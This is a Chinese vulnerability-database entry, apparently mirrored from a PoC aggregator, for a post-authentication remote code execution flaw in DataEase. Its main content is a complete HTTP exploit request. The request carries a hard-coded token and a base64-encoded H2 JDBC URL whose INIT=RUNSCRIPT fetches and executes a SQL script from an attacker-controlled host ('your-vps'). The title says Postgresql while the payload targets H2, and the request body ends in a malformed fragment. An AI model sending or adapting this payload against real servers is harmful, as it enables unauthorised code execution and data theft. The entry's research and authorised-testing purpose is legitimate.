---
title: DataEase Postgresql 后台远程代码执行漏洞
cve: ''
severity: 高危
type: 远程代码执行
vendor: postgresql
product: DataEase
published: '2025-07-01 10:56:32'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2e4d9ffb-ef71-4f3d-9c45-61ef4c319989
biupoc_url: https://poc.biu.life/ti/Qiw7QlW3l58rSNuaqIuxzrEcOywUjpcJGiF-DgJQ0jogrh-bwDv-BVEaGjoN6Yvy_ooufpD3s12ucoPmrFYl5TDBfzIIBkLLsAMb_og
references:
- https://github.com/Feng-Huang-0520/DataEase_Postgresql_JDBC_Bypass-CVE-2025-49002
- https://blog.csdn.net/murphysec/article/details/149034635
- https://github.com/dataease/dataease/security/advisories/GHSA-q726-5pr9-x7gm
- https://www.sentinelone.com/vulnerability-database/cve-2024-47074/
- https://cloud.tencent.com/developer/article/2570282
- https://github.com/Feng-Huang-0520/DataEase_Postgresql_JDBC_Bypass-CVE-2025-49002/blob/main/poc.py
- https://avd.aliyun.com/product?prod=dataease
- https://cve.imfht.com/detail/CVE-2025-53005
---

# DataEase Postgresql 后台远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Qiw7QlW3l58rSNuaqIuxzrEcOywUjpcJGiF-DgJQ0jogrh-bwDv-BVEaGjoN6Yvy_ooufpD3s12ucoPmrFYl5TDBfzIIBkLLsAMb_og) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程代码执行
- **影响产品**：DataEase
- **收录日期**：2025-07-01 10:56:32
- **PoC 状态**：Public

## 描述

远程代码执行漏洞是指攻击者通过某些漏洞在服务器上执行任意代码，这通常是由于应用程序对外部输入的验证不足或处理不当造成的。攻击者可以利用这个漏洞上传恶意代码或直接通过HTTP请求发送恶意代码，从而控制服务器，进行包括数据窃取、网站篡改、服务器资源滥用等在内的多种恶意行为。

## PoC

```http
POST /de2api/datasource/validate HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br, zstd
sec-ch-ua: "Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like
Gecko) Chrome/135.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
X-DE-TOKEN: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1aWQiOjEsIm9pZCI6MX0.a5QYOfZDYlhAy-
zUMYzKBBvCUs1ogZhjwKV5SBTECt8
Accept-Language: zh-CN
Sec-Fetch-Dest: empty
sec-ch-ua-mobile: ?0
Sec-Fetch-Site: same-origin
sec-ch-ua-platform: "Windows"
Content-Type: application/json
Sec-Fetch-Mode: cors
Content-Length: 821

{
"id": "",
"name": "11",
"description": "",
"type": "h2",
"apiConfiguration": [],
"paramsConfiguration": [],
"enableDataFill": false,
"configuration":
"eyJkYXRhQmFzZSI6IiIsImpkYmMiOiJqZGJjOmgyOm1lbTp0ZXN0ZGI7VFJBQ0VfTEVWRUxfU1lTVEVNX09VVD0
zO2luaXQ9UlVuU0NSSVBUIEZST00gJ2h0dHA6Ly95b3VyLXZwczoyMzMzL3BvYy5zcWwnIiwidXJsVHlwZSI6Imp
kYmNVcmwiLCJzc2hUeXBlIjoicGFzc3dvcmQiLCJleHRyYVBhcmFtcyI6IiIsInVzZXJuYW1lIjoiMTIzIiwicGF
zc3dvcmQiOiIxMjMiLCJob3N0IjoiIiwiYXV0aE1ldGhvZCI6IiIsInBvcnQiOjAsImluaXRpYWxQb29sU2l6ZSI
6NSwibWluUG9vbFNpemUiOjUsIm1heFBvb2xTaXplIjo1LCJxdWVyeVRpbWVvdXQiOjMwfQ(""
}
```

独立文件：[`pocs/2025/2025_dataease-postgresql-后台远程代码执行漏洞.http`](../../pocs/2025/2025_dataease-postgresql-后台远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/2e4d9ffb-ef71-4f3d-9c45-61ef4c319989
- https://github.com/Feng-Huang-0520/DataEase_Postgresql_JDBC_Bypass-CVE-2025-49002
- https://blog.csdn.net/murphysec/article/details/149034635
- https://github.com/dataease/dataease/security/advisories/GHSA-q726-5pr9-x7gm
- https://www.sentinelone.com/vulnerability-database/cve-2024-47074/
- https://cloud.tencent.com/developer/article/2570282
- https://github.com/Feng-Huang-0520/DataEase_Postgresql_JDBC_Bypass-CVE-2025-49002/blob/main/poc.py
- https://avd.aliyun.com/product?prod=dataease
- https://cve.imfht.com/detail/CVE-2025-53005
